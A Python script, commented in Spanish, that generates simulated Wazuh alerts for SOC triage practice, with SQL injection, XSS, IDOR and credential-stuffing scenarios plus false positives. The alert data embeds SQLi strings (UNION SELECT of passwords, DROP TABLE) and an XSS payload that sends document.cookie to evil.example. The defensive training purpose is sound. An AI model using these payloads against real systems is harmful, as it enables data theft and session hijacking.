#!/usr/bin/env python3
"""Genera alertas ficticias en formato Wazuh 4 (JSONL) para practicar triage con SOC IA.

Uso:
    python3 simulador/generar_alertas.py                 # escribe simulador/alertas.jsonl
    python3 simulador/generar_alertas.py -o salida.jsonl
    python3 simulador/generar_alertas.py --escenarios sqli,idor

Todo es inventado: IP de documentación (RFC 5737), dominios .example. Las fechas son
recientes (relativas a "ahora"). Mezcla ataques reales y falsos positivos a propósito.
"""
from __future__ import annotations

import argparse
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

AHORA = datetime.now(timezone.utc)
WEB = {"id": "001", "name": "web-01", "ip": "10.0.1.11"}
APP = {"id": "002", "name": "app-02", "ip": "10.0.1.12"}
DB = {"id": "003", "name": "db-01", "ip": "10.0.2.21"}
GW = {"id": "004", "name": "gw-01", "ip": "10.0.0.1"}
ATACANTE = "203.0.113.45"
ATACANTE2 = "198.51.100.77"


def alerta(minutos_atras: float, regla: int, nivel: int, titulo: str, agente: dict, log: str,
           ubicacion: str, grupos: list[str], mitre: tuple[list, list, list] | None = None, **data) -> dict:
    r = {"level": nivel, "description": titulo, "id": str(regla), "firedtimes": 1, "groups": grupos}
    if mitre:
        r["mitre"] = {"id": mitre[0], "tactic": mitre[1], "technique": mitre[2]}
    return {
        "timestamp": (AHORA - timedelta(minutes=minutos_atras)).strftime("%Y-%m-%dT%H:%M:%S.000+0000"),
        "rule": r, "agent": agente, "manager": {"name": "wazuh-manager"},
        "full_log": log, "location": ubicacion, "decoder": {"name": "web-accesslog"}, "data": data,
    }


def linea_web(ip: str, minuto: float, metodo: str, ruta: str, codigo: int, tam: int, agente: str = "Mozilla/5.0") -> str:
    t = (AHORA - timedelta(minutes=minuto)).strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{t}] "{metodo} {ruta} HTTP/1.1" {codigo} {tam} "-" "{agente}"'


def sqli() -> list[dict]:
    """ATAQUE REAL: SQL injection que termina extrayendo datos (200 con respuesta grande)."""
    cargas = ["/login?user=admin'--", "/productos?id=1' OR '1'='1", "/productos?id=1 UNION SELECT null,null--",
              "/productos?id=1 UNION SELECT username,password FROM users--", "/productos?id=1;DROP TABLE users--"]
    out = []
    for i, ruta in enumerate(cargas):
        codigo, tam = (500, 312) if i < 2 else (200, 48211 if i == 3 else 1204)
        m = 50 - i * 2
        out.append(alerta(m, 31103, 7, "SQL injection attempt.", WEB, linea_web(ATACANTE, m, "GET", ruta, codigo, tam, "sqlmap/1.7"),
                          "/var/log/nginx/access.log", ["web", "accesslog", "attack", "sql_injection"],
                          (["T1190"], ["Initial Access"], ["Exploit Public-Facing Application"]),
                          srcip=ATACANTE, id=str(codigo), url=ruta, protocol="GET"))
    return out


def xss() -> list[dict]:
    """ATAQUE REAL (intento): XSS reflejado, bloqueado por el WAF (403)."""
    cargas = ["/buscar?q=<script>alert(1)</script>", "/buscar?q=%3Cimg%20src=x%20onerror=alert(document.cookie)%3E",
              "/perfil?nombre=<svg/onload=fetch('//evil.example/c?'+document.cookie)>"]
    return [alerta(120 - i * 3, 31105, 6, "XSS (Cross Site Scripting) attempt.", WEB,
                   linea_web(ATACANTE2, 120 - i * 3, "GET", r, 403, 199), "/var/log/nginx/access.log",
                   ["web", "accesslog", "attack", "xss"], (["T1189"], ["Initial Access"], ["Drive-by Compromise"]),
                   srcip=ATACANTE2, id="403", url=r, protocol="GET") for i, r in enumerate(cargas)]


def idor() -> list[dict]:
    """ATAQUE REAL: usuario autenticado recorre ids de otros usuarios (enumeración IDOR)."""
    out = []
    for i, uid in enumerate(range(1001, 1013)):
        m = 30 - i * 0.4
        out.append(alerta(m, 100210, 8, "Possible IDOR: sequential object id enumeration by one session.", APP,
                          linea_web("192.0.2.58", m, "GET", f"/api/cuentas/{uid}/movimientos", 200, 2310 + i, "python-requests/2.31"),
                          "/var/log/app/access.log", ["web", "accesslog", "idor"],
                          (["T1087"], ["Discovery"], ["Account Discovery"]),
                          srcip="192.0.2.58", id="200", url=f"/api/cuentas/{uid}/movimientos", dstuser="cliente_8842"))
    return out


def credenciales() -> list[dict]:
    """ATAQUE REAL: credential stuffing en /login con muchos usuarios distintos, uno entra."""
    rnd = random.Random(7)
    usuarios = ["maria", "jperez", "admin", "lucia", "soporte", "carlos", "ana", "ventas", "tomas", "marta", "gerencia"]
    out = []
    for i, u in enumerate(usuarios):
        m = 75 - i * 0.3
        out.append(alerta(m, 100100, 10, "Multiple failed logins from the same source (credential stuffing).", APP,
                          f"app[2211]: login failed user={u} ip={ATACANTE2} ua=python-requests reason=bad_password",
                          "/var/log/app/auth.log", ["web", "authentication_failures"],
                          (["T1110.004"], ["Credential Access"], ["Credential Stuffing"]),
                          srcip=ATACANTE2, srcuser=u, id=str(rnd.randint(1000, 9999))))
    out.append(alerta(72, 100101, 3, "Login success.", APP, f"app[2211]: login ok user=gerencia ip={ATACANTE2} mfa=none",
                      "/var/log/app/auth.log", ["web", "authentication_success"], (["T1078"], ["Initial Access"], ["Valid Accounts"]),
                      srcip=ATACANTE2, dstuser="gerencia"))
    return out


def falsos_positivos() -> list[dict]:
    """NO SON ATAQUES: sirven para practicar a descartar."""
    out = []
    # Escáner de vulnerabilidades interno autorizado
    for i, p in enumerate(["/admin", "/.git/config", "/phpmyadmin/", "/wp-login.php", "/backup.zip"]):
        out.append(alerta(200 - i * 0.1, 31101, 6, "Web server 400 error code.", WEB,
                          linea_web("10.0.9.15", 200 - i * 0.1, "GET", p, 404, 162, "Nessus SOC"),
                          "/var/log/nginx/access.log", ["web", "accesslog", "web_scan"], srcip="10.0.9.15", id="404", url=p))
    # Backup nocturno que reinicia el servicio de base de datos
    out.append(alerta(300, 502, 3, "Wazuh server started.", DB, "ossec: Agent started: 'db-01->any'.", "wazuh-agent",
                      ["ossec"], srcuser="root"))
    # Usuario real que olvidó la clave y la corrige al tercer intento
    for i, ok in enumerate([False, False, True]):
        out.append(alerta(15 - i, 100100 if not ok else 100101, 5 if not ok else 3,
                          "Failed login." if not ok else "Login success.", APP,
                          f"app[2211]: login {'failed' if not ok else 'ok'} user=lucia ip=192.0.2.200 mfa={'totp' if ok else 'none'}",
                          "/var/log/app/auth.log", ["web", "authentication_failures" if not ok else "authentication_success"],
                          srcip="192.0.2.200", srcuser="lucia"))
    return out


ESCENARIOS = {"sqli": sqli, "xss": xss, "idor": idor, "credenciales": credenciales, "falsos_positivos": falsos_positivos}


def main() -> None:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("-o", "--salida", default=str(Path(__file__).with_name("alertas.jsonl")))
    p.add_argument("--escenarios", default=",".join(ESCENARIOS), help="lista separada por comas: " + ", ".join(ESCENARIOS))
    a = p.parse_args()
    elegidos = [e.strip() for e in a.escenarios.split(",") if e.strip()]
    desconocidos = [e for e in elegidos if e not in ESCENARIOS]
    if desconocidos:
        raise SystemExit(f"Escenario desconocido: {', '.join(desconocidos)}. Opciones: {', '.join(ESCENARIOS)}")
    docs = [d for e in elegidos for d in ESCENARIOS[e]()]
    docs.sort(key=lambda d: d["timestamp"])
    Path(a.salida).write_text("\n".join(json.dumps(d, ensure_ascii=False) for d in docs) + "\n", encoding="utf-8")
    print(f"{len(docs)} alertas simuladas en {a.salida}")


if __name__ == "__main__":
    main()
